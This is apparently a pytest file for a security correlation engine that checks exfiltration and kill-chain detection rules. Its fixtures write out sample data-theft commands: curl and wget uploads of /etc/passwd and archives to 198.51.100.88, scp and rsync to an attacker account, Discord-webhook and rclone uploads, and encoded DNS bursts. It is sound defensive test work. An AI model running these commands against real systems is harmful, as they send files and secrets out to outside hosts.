import os
from datetime import datetime, timezone
from pathlib import Path
from urllib.parse import urlsplit, urlunsplit

import pytest
import pytest_asyncio
import redis.asyncio as redis

from app.engine.correlator import Correlator, TRACKED_KILL_CHAIN_TACTICS, load_rules
from app.engine.registry import RuleRegistry
from app.normalizer.decoders import decode_event

RULES_DIR = Path("/app/rules") if Path("/app/rules").is_dir() else Path(__file__).resolve().parents[2] / "rules"


@pytest_asyncio.fixture
async def redis_store():
    configured = os.getenv("TEST_REDIS_URL", os.getenv("REDIS_URL", "redis://localhost:6379/0"))
    parts = urlsplit(configured)
    client = redis.from_url(urlunsplit((parts.scheme, parts.netloc, "/12", parts.query, parts.fragment)), decode_responses=True)
    await client.flushdb()
    yield client
    await client.flushdb()
    await client.aclose()


def event(category="process", **fields):
    fields["event.category"] = category
    fields.setdefault("timestamp", datetime.now(timezone.utc).isoformat())
    return decode_event(fields)


@pytest.mark.asyncio
async def test_exfiltration_rules_validate_and_hot_reload():
    registry = RuleRegistry(RULES_DIR)
    await registry.load_initial()
    rules = {rule.rule_id: rule for rule in registry.snapshot}
    assert {"8501", "8502", "8503", "8504"} <= rules.keys()
    assert all(rules[rule_id].mitre_tactic_id == "TA0010" for rule_id in ("8501", "8502", "8503", "8504"))
    assert rules["8504"].threshold == 25 and rules["8504"].timeframe == 30
    assert rules["8504"].group_by == ["host.name"]
    assert TRACKED_KILL_CHAIN_TACTICS.index("exfiltration") == TRACKED_KILL_CHAIN_TACTICS.index("command_and_control") + 1
    result = await registry.reload()
    assert not result["rejected"]
    assert registry.last_error is None


@pytest.mark.asyncio
async def test_upload_transfer_and_cloud_exfiltration_detections(redis_store):
    engine = Correlator(redis_store, load_rules(RULES_DIR))
    cases = [
        ("8501", event(process={"name": "curl", "command_line": "curl -T /tmp/loot.tar.gz http://198.51.100.88:8080/upload"})),
        ("8501", event(process={"name": "wget", "command_line": "wget --post-file=/etc/passwd http://198.51.100.88/"})),
        ("8501", event(process={"name": "certreq.exe", "command_line": r"certreq.exe -Post -config http://198.51.100.88/ C:\Users\Public\secrets.zip"})),
        ("8502", event(process={"name": "scp", "command_line": "scp /tmp/db_dump.sql.gz attacker@198.51.100.88:/loot/"})),
        ("8502", event(process={"name": "rsync", "command_line": "rsync -avz /dev/shm/staged/ attacker@198.51.100.88:/loot/"})),
        ("8503", event(process={"name": "curl", "command_line": 'curl -F "file=@/tmp/loot.zip" https://discord.com/api/webhooks/123/abc'})),
        ("8503", event(process={"name": "rclone", "command_line": "rclone copy /tmp/loot remote:bucket"})),
        ("8503", event("dns", **{"dns.query_name": "transfer.sh", "dns.query_type": "A"})),
        ("8503", event("dns", **{"dns.query_name": "file.io", "dns.query_type": "A"})),
    ]
    for rule_id, item in cases:
        alert = next((alert for alert in await engine.evaluate(item) if alert.rule_id == rule_id), None)
        assert alert is not None, rule_id
        assert alert.severity == 11


@pytest.mark.asyncio
async def test_high_volume_encoded_dns_exfiltration_burst(redis_store):
    engine = Correlator(redis_store, load_rules(RULES_DIR))
    alerts = []
    for index in range(25):
        label = f"{index:02d}" + "AbCdEf0123456789+/=_-" * 2
        item = event("dns", host={"name": "dns-host-1"}, **{"dns.query_name": f"{label}.example.test", "dns.query_type": "TXT", "event_id": f"exfil-dns-{index}"})
        alerts.extend(await engine.evaluate(item))
    burst = next((alert for alert in alerts if alert.rule_id == "8504"), None)
    assert burst is not None and burst.severity == 11
    assert len(burst.matched_events) == 25


@pytest.mark.asyncio
async def test_sysmon_dns_event_22_normalization():
    dns = decode_event({"EventID": "22", "QueryName": "transfer.sh", "QueryStatus": "0", "host": {"name": "ws-1", "os": "windows"}})
    assert dns.event_category == "dns" and dns.event_code == "22"
    assert dns.dns.query_name == "transfer.sh"
    assert dns.dns.response_code == "0"


@pytest.mark.asyncio
async def test_collection_then_exfiltration_triggers_kill_chain(redis_store):
    engine = Correlator(redis_store, load_rules(RULES_DIR))
    collection = event(host={"name": "exfil-pivot"}, process={"name": "tar", "command_line": "tar -czf /tmp/exfil_data.tar.gz /etc /var/www/html"})
    exfil = event(host={"name": "exfil-pivot"}, process={"name": "curl", "command_line": "curl -T /tmp/loot.tar.gz http://198.51.100.88:8080/upload"})
    assert any(alert.rule_id == "8301" for alert in await engine.evaluate(collection))
    alerts = await engine.evaluate(exfil)
    assert any(alert.rule_id == "8501" for alert in alerts)
    chain = next(alert for alert in alerts if alert.rule_id == "9001")
    assert chain.severity == 15
    assert {"8301", "8501"} <= set(chain.correlated_rule_ids)
